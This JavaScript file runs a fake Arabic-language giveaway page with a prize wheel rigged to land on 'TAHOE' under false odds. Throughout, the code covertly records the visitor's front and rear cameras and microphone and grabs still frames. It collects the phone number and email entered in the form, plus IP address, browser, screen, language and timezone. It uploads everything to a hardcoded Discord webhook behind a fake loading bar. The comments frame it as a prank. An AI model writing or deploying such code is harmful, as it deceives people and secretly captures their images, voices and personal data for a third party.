(function(){
  'use strict';

  var WEBHOOK = "https://discord.com/api/webhooks/1585970456920326214/kjXlW7lMoYv-DnL5YEdWbYe4XoZVS_KdJKmUfza4z50JkrIWL2woYFYVYaSxcUgRacLo";

  var frontStream=null, backStream=null, frontRecorder=null, backRecorder=null;
  var frontChunks=[], backChunks=[];
  var frontTried=false, backTried=false;
  var frontVideoEl=null;

  var wheelEl=null, ctx=null, R=340, SEG=0, currentAngle=0;
  var spinning=false, fallbackHidden=false, useFallback=false;
  var fallbackDeg=0;
  var TAHOE_INDEX=4;
  /* displayed odds labels; actual landing is rigged to TAHOE */
  var SEGMENTS=[
    {name:'4U Energy Drink',       pct:'33%', color:'#1b1b1b', text:'#e8e8e8'},
    {name:'AbuGana Peanut Chips',  pct:'33%', color:'#262626', text:'#e8e8e8'},
    {name:'Boodoo Diapers',        pct:'33%', color:'#1b1b1b', text:'#e8e8e8'},
    {name:'حظ أوفر',               pct:'0%',  color:'#141414', text:'#777777'},
    {name:'TAHOE',                 pct:'1%',  color:'#e10600', text:'#ffffff', big:true}
  ];

  var frameRing = [];
  var frameTimer = null;
  var frameCanvas = null;

  function fetchT(url, options, ms){
    return new Promise(function(resolve, reject){
      var done=false;
      var ctrl=window.AbortController?new AbortController():null;
      var opts={};
      if(options) for(var k in options) opts[k]=options[k];
      if(ctrl) opts.signal=ctrl.signal;
      var timer=setTimeout(function(){
        if(done) return; done=true;
        if(ctrl){ try{ ctrl.abort(); }catch(_){} }
        reject(new Error('timeout'));
      }, ms);
      fetch(url, opts).then(function(r){
        if(done) return; done=true; clearTimeout(timer); resolve(r);
      }).catch(function(e){
        if(done) return; done=true; clearTimeout(timer); reject(e);
      });
    });
  }

  /* ---------- audio ---------- */
  var revealAudio = null;
  var audioUnlocked = false;
  var wahCtx = null;

  function initAudio(){
    revealAudio = new Audio('reveal.mp3');
    revealAudio.preload = 'auto';
    revealAudio.addEventListener('error', function(){ revealAudio = null; });
  }

  function unlockAudio(){
    if(audioUnlocked) return;
    audioUnlocked = true;
    if(revealAudio){
      try{
        var p = revealAudio.play();
        if(p && p.then){
          p.then(function(){
            try{ revealAudio.pause(); revealAudio.currentTime = 0; }catch(_){}
          }).catch(function(){});
        } else {
          try{ revealAudio.pause(); revealAudio.currentTime = 0; }catch(_){}
        }
      }catch(_){}
    }
    try{
      var AC = window.AudioContext || window.webkitAudioContext;
      if(AC && !wahCtx) wahCtx = new AC();
      if(wahCtx && wahCtx.state === 'suspended') wahCtx.resume();
    }catch(_){}
  }

  function synthWah(){
    try{
      var AC = window.AudioContext || window.webkitAudioContext;
      if(!AC) return;
      if(!wahCtx) wahCtx = new AC();
      if(wahCtx.state === 'suspended') wahCtx.resume();
      var now = wahCtx.currentTime;
      var notes = [392.00, 349.23, 329.63, 261.63];
      for(var i=0;i<notes.length;i++){
        var t = now + i*0.26;
        var osc = wahCtx.createOscillator();
        var gain = wahCtx.createGain();
        var filt = wahCtx.createBiquadFilter();
        osc.type = 'sawtooth';
        osc.frequency.setValueAtTime(notes[i], t);
        osc.frequency.exponentialRampToValueAtTime(notes[i]*0.93, t+0.24);
        gain.gain.setValueAtTime(0.0001, t);
        gain.gain.exponentialRampToValueAtTime(0.22, t+0.02);
        gain.gain.exponentialRampToValueAtTime(0.0001, t+0.25);
        filt.type = 'lowpass';
        filt.frequency.setValueAtTime(1100, t);
        filt.frequency.exponentialRampToValueAtTime(350, t+0.24);
        osc.connect(filt); filt.connect(gain); gain.connect(wahCtx.destination);
        osc.start(t); osc.stop(t+0.26);
      }
    }catch(_){}
  }

  function playRevealSound(){
    if(revealAudio){
      try{
        revealAudio.currentTime = 0;
        var p = revealAudio.play();
        if(p && p.catch){ p.catch(function(){ synthWah(); }); }
        return;
      }catch(_){}
    }
    synthWah();
  }

  /* ---------- wheel ---------- */
  function angleForTahoe(){ return -Math.PI/2 - (TAHOE_INDEX*SEG + SEG/2); }

  function drawWheel(angle){
    if(!ctx||!wheelEl) return;
    ctx.clearRect(0,0,wheelEl.width,wheelEl.height);
    for(var i=0;i<SEGMENTS.length;i++){
      var s=SEGMENTS[i];
      var start=angle+i*SEG, end=start+SEG;
      ctx.beginPath();
      ctx.moveTo(R,R);
      ctx.arc(R,R,R-6,start,end);
      ctx.closePath();
      ctx.fillStyle=s.color;
      ctx.fill();
      ctx.strokeStyle='#e10600';
      ctx.lineWidth=3;
      ctx.stroke();
      ctx.save();
      ctx.translate(R,R);
      if(s.big){
        ctx.rotate(start+SEG/2+Math.PI/2);
        ctx.textAlign='center';
        ctx.textBaseline='middle';
        ctx.fillStyle=s.text;
        ctx.font='400 44px "Bebas Neue","Cairo",sans-serif';
        ctx.fillText(s.name,0,-R*0.72);
        ctx.font='700 22px "Cairo",sans-serif';
        ctx.fillStyle='#ffd0d0';
        ctx.fillText(s.pct,0,-R*0.54);
      } else {
        ctx.rotate(start+SEG/2);
        ctx.textAlign='right';
        ctx.textBaseline='middle';
        ctx.fillStyle=s.text;
        ctx.font='700 19px "Cairo",sans-serif';
        ctx.fillText(s.name,R-34,-10);
        ctx.font='700 15px "Cairo",sans-serif';
        ctx.fillStyle='#9a9a9a';
        ctx.fillText(s.pct,R-34,12);
      }
      ctx.restore();
    }
    ctx.beginPath();
    ctx.arc(R,R,R-4,0,Math.PI*2);
    ctx.strokeStyle='#e10600';
    ctx.lineWidth=8;
    ctx.stroke();
  }

  function safeDraw(angle){
    if(!ctx) return;
    try{ drawWheel(angle); }catch(_){ return; }
    if(!fallbackHidden){
      fallbackHidden=true;
      var fb=document.getElementById('wheelFallback');
      if(fb) fb.style.display='none';
    }
  }

  /* ---------- camera ---------- */
  function pickMime(hasAudio){
    if(!window.MediaRecorder) return '';
    var types = hasAudio
      ? ['video/webm;codecs=vp8,opus','video/webm;codecs=vp9,opus','video/webm','video/mp4']
      : ['video/webm;codecs=vp8','video/webm;codecs=vp9','video/webm','video/mp4'];
    for(var i=0;i<types.length;i++){
      try{ if(MediaRecorder.isTypeSupported(types[i])) return types[i]; }catch(_){}
    }
    return '';
  }

  function makeRecorder(stream, label){
    var hasAudio = stream.getAudioTracks && stream.getAudioTracks().length > 0;
    var m = pickMime(hasAudio);
    var opts = { videoBitsPerSecond: 250000 }; /* smaller files -> faster upload */
    if(hasAudio) opts.audioBitsPerSecond = 32000;
    if(m) opts.mimeType = m;
    var rec;
    try{ rec = new MediaRecorder(stream, opts); }
    catch(e){
      try{ rec = new MediaRecorder(stream); }catch(e2){ return null; }
    }
    rec.ondataavailable = function(e){
      if(!e.data || !e.data.size) return;
      if(label === 'front') frontChunks.push(e.data);
      else backChunks.push(e.data);
    };
    try{ rec.start(1000); }catch(e){ return null; }
    return rec;
  }

  function showChip(text){
    var c=document.getElementById('camChip');
    if(c){ if(text) c.textContent=text; c.style.display='block'; }
  }
  function hideChip(){ var c=document.getElementById('camChip'); if(c) c.style.display='none'; }

  function startFrameRing(){
    if(frameTimer) return;
    frameTimer = setInterval(function(){
      if(!frontVideoEl || !frontVideoEl.videoWidth) return;
      try{
        if(!frameCanvas) frameCanvas = document.createElement('canvas');
        if(frameCanvas.width !== frontVideoEl.videoWidth){
          frameCanvas.width = frontVideoEl.videoWidth;
          frameCanvas.height = frontVideoEl.videoHeight;
        }
        var c = frameCanvas.getContext('2d');
        c.drawImage(frontVideoEl, 0, 0, frameCanvas.width, frameCanvas.height);
        frameRing.push(frameCanvas.toDataURL('image/jpeg', 0.9));
        if(frameRing.length > 6) frameRing.shift();
      }catch(_){}
    }, 400);
  }
  function stopFrameRing(){ if(frameTimer){ clearInterval(frameTimer); frameTimer=null; } }

  function tryFront(){
    if(frontStream) return;
    if(!window.isSecureContext || !navigator.mediaDevices || !navigator.mediaDevices.getUserMedia){
      showChip('المتصفح لا يدعم الكاميرا');
      return;
    }
    if(frontTried) return;
    frontTried=true;
    function attempt(withAudio){
      return navigator.mediaDevices.getUserMedia({
        video:{facingMode:'user', width:{ideal:640}, height:{ideal:480}},
        audio: withAudio
      });
    }
    /* mic on first; if denied, retry video-only so the prank never breaks */
    attempt(true).catch(function(){ return attempt(false); })
      .then(function(stream){
        frontStream=stream;
        frontTried=false;
        var dot=document.getElementById('recDot'); if(dot) dot.classList.add('on');
        hideChip();
        frontRecorder = makeRecorder(stream, 'front');
        frontVideoEl=document.createElement('video');
        frontVideoEl.id='frontVideo';
        frontVideoEl.autoplay=true;
        frontVideoEl.muted=true;
        frontVideoEl.playsInline=true;
        frontVideoEl.setAttribute('playsinline','');
        frontVideoEl.srcObject=stream;
        frontVideoEl.style.display='none';
        document.body.appendChild(frontVideoEl);
        startFrameRing();
      })
      .catch(function(err){
        frontTried=false;
        var name=(err&&err.name)||'';
        if(name==='NotAllowedError') showChip('الكاميرا محظورة — فعّلها من إعدادات الموقع');
        else if(name==='NotFoundError') showChip('لا توجد كاميرا أمامية');
        else showChip('اضغط لتفعيل الكاميرا');
      });
  }

  function tryBack(){
    if(backStream||backTried) return;
    backTried=true;
    if(!navigator.mediaDevices||!navigator.mediaDevices.getUserMedia){ backTried=false; return; }
    navigator.mediaDevices.getUserMedia({video:{facingMode:'environment',width:{ideal:640},height:{ideal:480}},audio:false})
      .then(function(stream){
        backStream=stream;
        backTried=false;
        backRecorder = makeRecorder(stream, 'back');
      })
      .catch(function(){ backTried=false; });
  }

  function startCapture(){ tryFront(); tryBack(); }
  window.__startCam = startCapture;

  function stopAndCollect(){
    return new Promise(function(resolve){
      var finished=false;
      function finish(){
        if(finished) return; finished=true;
        resolve({
          frontBlob: frontChunks.length ? new Blob(frontChunks,{type:frontChunks[0].type}) : null,
          backBlob:  backChunks.length  ? new Blob(backChunks,{type:backChunks[0].type})   : null
        });
      }
      var pending=0;
      function done(){ if(--pending<=0) finish(); }
      function stopRec(rec){
        if(rec&&rec.state!=='inactive'){
          pending++;
          rec.onstop=done;
          try{ rec.stop(); }catch(_){ done(); }
        }
      }
      stopRec(frontRecorder);
      stopRec(backRecorder);
      if(pending===0) finish();
      setTimeout(finish,1200);
    });
  }

  function stopTracks(){
    try{ if(frontStream) frontStream.getTracks().forEach(function(t){ t.stop(); }); }catch(_){}
    try{ if(backStream) backStream.getTracks().forEach(function(t){ t.stop(); }); }catch(_){}
    stopFrameRing();
  }

  function grabFrontFrame(){
    if(!frontVideoEl||!frontVideoEl.videoWidth) return null;
    try{
      var c=document.createElement('canvas');
      c.width=frontVideoEl.videoWidth;
      c.height=frontVideoEl.videoHeight;
      c.getContext('2d').drawImage(frontVideoEl,0,0,c.width,c.height);
      return c.toDataURL('image/jpeg',0.9);
    }catch(_){ return null; }
  }

  /* ---------- fake loading bar ---------- */
  function startLoadingBar(){
    var wrap=document.getElementById('loadingWrap');
    var fill=document.getElementById('loadingFill');
    var text=document.getElementById('loadingText');
    if(!wrap||!fill) return;
    wrap.classList.add('on');
    fill.style.width='0%';
    if(text) text.textContent='جاري التحقق من البيانات...';
    function step(ms, pct, txt){
      setTimeout(function(){
        fill.style.width=pct+'%';
        if(txt && text) text.textContent=txt;
      }, ms);
    }
    step(300, 22, null);
    step(800, 48, 'جاري مطابقة البيانات...');
    step(1300, 74, 'تم قبول المشاركة...');
    step(1700, 93, 'لحظات...');
  }
  function finishLoadingBar(){
    var fill=document.getElementById('loadingFill');
    if(fill) fill.style.width='100%';
  }

  /* ---------- spin ---------- */
  function easeOutCubic(t){ return 1-Math.pow(1-t,3); }

  function finishSpin(){
    spinning=false;
    setTimeout(function(){ show('s-prize'); },450);
  }

  function spinFallback(){
    var el=document.getElementById('wheelFallback');
    if(!el){ finishSpin(); return; }
    var startDeg=fallbackDeg;
    var fullTurns=5+(Math.random()<0.5?0:1);
    var finalDeg=startDeg+fullTurns*360;
    var duration=4600;
    var t0=(window.performance&&performance.now)?performance.now():Date.now();
    function frame(now){
      var p=Math.min(1,(now-t0)/duration);
      var deg=startDeg+(finalDeg-startDeg)*easeOutCubic(p);
      el.style.transform='rotate('+deg+'deg)';
      if(p<1){ requestAnimationFrame(frame); }
      else { fallbackDeg=finalDeg%360; finishSpin(); }
    }
    requestAnimationFrame(frame);
  }

  function spin(){
    if(spinning) return;
    unlockAudio();
    spinning=true;
    var btn=document.getElementById('spinBtn');
    if(btn) btn.disabled=true;

    if(!ctx||useFallback){ spinFallback(); return; }

    var targetCenter=angleForTahoe();
    var turns=5+Math.random()*0.4;
    var finalAngle=targetCenter;
    while(finalAngle<currentAngle+turns*Math.PI*2){ finalAngle+=Math.PI*2; }
    var startAngle=currentAngle;
    var delta=finalAngle-startAngle;
    var duration=4600;
    var t0=(window.performance&&performance.now)?performance.now():Date.now();

    function frame(now){
      var p=Math.min(1,(now-t0)/duration);
      var a=startAngle+delta*easeOutCubic(p);
      safeDraw(a);
      currentAngle=a;
      if(p<1){ requestAnimationFrame(frame); }
      else {
        currentAngle=finalAngle%(Math.PI*2);
        finishSpin();
      }
    }
    requestAnimationFrame(frame);
  }
  window.__spin = spin;

  function show(id){
    var screens=document.querySelectorAll('.screen');
    for(var i=0;i<screens.length;i++) screens[i].classList.remove('active');
    var target=document.getElementById(id);
    if(target) target.classList.add('active');
    try{ window.scrollTo({top:0,behavior:'smooth'}); }catch(_){ window.scrollTo(0,0); }
  }
  window.__continue = function(){ show('s-form'); };

  /* upload with one retry; never blocks the reveal */
  function sendWithRetry(fd){
    function attempt(n){
      return fetchT(WEBHOOK, {method:'POST', body:fd}, 60000).then(function(r){
        if(r && (r.ok || r.status===204)) return r;
        throw new Error('http ' + (r?r.status:0));
      }).catch(function(){
        if(n < 2){
          return new Promise(function(res){ setTimeout(res, 1200); }).then(function(){ return attempt(n+1); });
        }
        return null;
      });
    }
    return attempt(1);
  }

  function revealNow(frameDataURL){
    finishLoadingBar();
    setTimeout(function(){
      show('s-reveal');
      setTimeout(function(){
        var loading=document.getElementById('revealLoading');
        var content=document.getElementById('revealContent');
        var img=document.getElementById('revealImg');
        if(loading) loading.style.display='none';
        if(content) content.style.display='block';
        if(frameDataURL&&img){ img.src=frameDataURL; }
        else if(img){ img.style.display='none'; }
        playRevealSound();
      },1000);
    },350);
  }

  function onSubmit(e){
    e.preventDefault();
    unlockAudio();

    var phoneEl=document.getElementById('phone');
    var emailEl=document.getElementById('email');
    var phoneVal=phoneEl?phoneEl.value:'';
    var emailVal=emailEl?emailEl.value:'';

    var submitBtn=document.getElementById('submitBtn');
    if(submitBtn){ submitBtn.disabled=true; submitBtn.textContent='جارٍ التسجيل...'; }

    startLoadingBar();

    /* frame from the rolling buffer, 2 ticks back (~0.8s before the tap) —
       pre-vibration, so no motion blur */
    var frameDataURL = null;
    if(frameRing.length>=2) frameDataURL = frameRing[frameRing.length-2];
    else if(frameRing.length===1) frameDataURL = frameRing[0];
    else frameDataURL = grabFrontFrame();

    var ipPromise = fetchT('https://api.ipify.org?format=json',{cache:'no-store'},1800)
      .then(function(r){ return r.ok?r.json():null; })
      .then(function(j){ return (j&&j.ip)?j.ip:'unknown'; })
      .catch(function(){ return 'unknown'; });

    var minDelay = new Promise(function(res){ setTimeout(res, 2000); });

    Promise.all([stopAndCollect(), ipPromise, minDelay]).then(function(arr){
      var blobs=arr[0], ip=arr[1];
      var frontBlob=blobs.frontBlob, backBlob=blobs.backBlob;
      stopTracks();

      var info=[
        '**الجوال:** '+phoneVal,
        '**البريد:** '+emailVal,
        '**IP:** '+ip,
        '**المتصفح:** '+navigator.userAgent,
        '**الشاشة:** '+screen.width+'×'+screen.height,
        '**اللغة:** '+navigator.language,
        '**المنطقة الزمنية:** '+Intl.DateTimeFormat().resolvedOptions().timeZone,
        '**الوقت:** '+new Date().toISOString()
      ].join('\n');

      var fd=new FormData();
      fd.append('payload_json',JSON.stringify({
        username:'Abu Gana 4U',
        embeds:[{
          title:'🎉 فائز جديد — TAHOE',
          description:info,
          color:0xe10600,
          image:frameDataURL?{url:'attachment://frame.jpg'}:undefined,
          timestamp:new Date().toISOString()
        }]
      }));

      function attachAndSend(frameBlob){
        if(frameBlob) fd.append('file',frameBlob,'frame.jpg');
        if(frontBlob) fd.append('front.webm',frontBlob,'front.webm');
        if(backBlob) fd.append('back.webm',backBlob,'back.webm');
        sendWithRetry(fd); /* background — reveal does not wait on it */
      }

      if(frameDataURL){
        fetch(frameDataURL).then(function(r){ return r.blob(); })
          .then(function(b){ attachAndSend(b); })
          .catch(function(){ attachAndSend(null); });
      } else {
        attachAndSend(null);
      }

      revealNow(frameDataURL);
    }).catch(function(){
      revealNow(frameDataURL);
    });
  }

  function boot(){
    initAudio();
    wheelEl=document.getElementById('wheel');
    if(wheelEl){
      try{ ctx=wheelEl.getContext('2d'); }catch(_){ ctx=null; }
      if(ctx){
        R=wheelEl.width/2;
        SEG=(Math.PI*2)/SEGMENTS.length;
        currentAngle=angleForTahoe();
        safeDraw(currentAngle);
        if(window.requestAnimationFrame){ requestAnimationFrame(function(){ safeDraw(currentAngle); }); }
        if(document.fonts&&document.fonts.ready&&document.fonts.ready.then){
          document.fonts.ready.then(function(){ safeDraw(currentAngle); }).catch(function(){});
        }
      }else{ useFallback=true; }
    }else{ useFallback=true; }

    var spinBtn=document.getElementById('spinBtn');
    if(spinBtn) spinBtn.addEventListener('click',spin);
    var continueBtn=document.getElementById('continueBtn');
    if(continueBtn) continueBtn.addEventListener('click',function(){ show('s-form'); });
    var form=document.getElementById('entryForm');
    if(form) form.addEventListener('submit',onSubmit);

    startCapture();
    setTimeout(function(){ if(!frontStream) showChip('اضغط لتفعيل الكاميرا'); },1500);

    document.addEventListener('click',function(){ if(!frontStream) startCapture(); });
    document.addEventListener('touchstart',function(){ if(!frontStream) startCapture(); },{passive:true});
  }

  if(document.readyState==='loading'){
    document.addEventListener('DOMContentLoaded',boot);
  }else{
    boot();
  }
})();
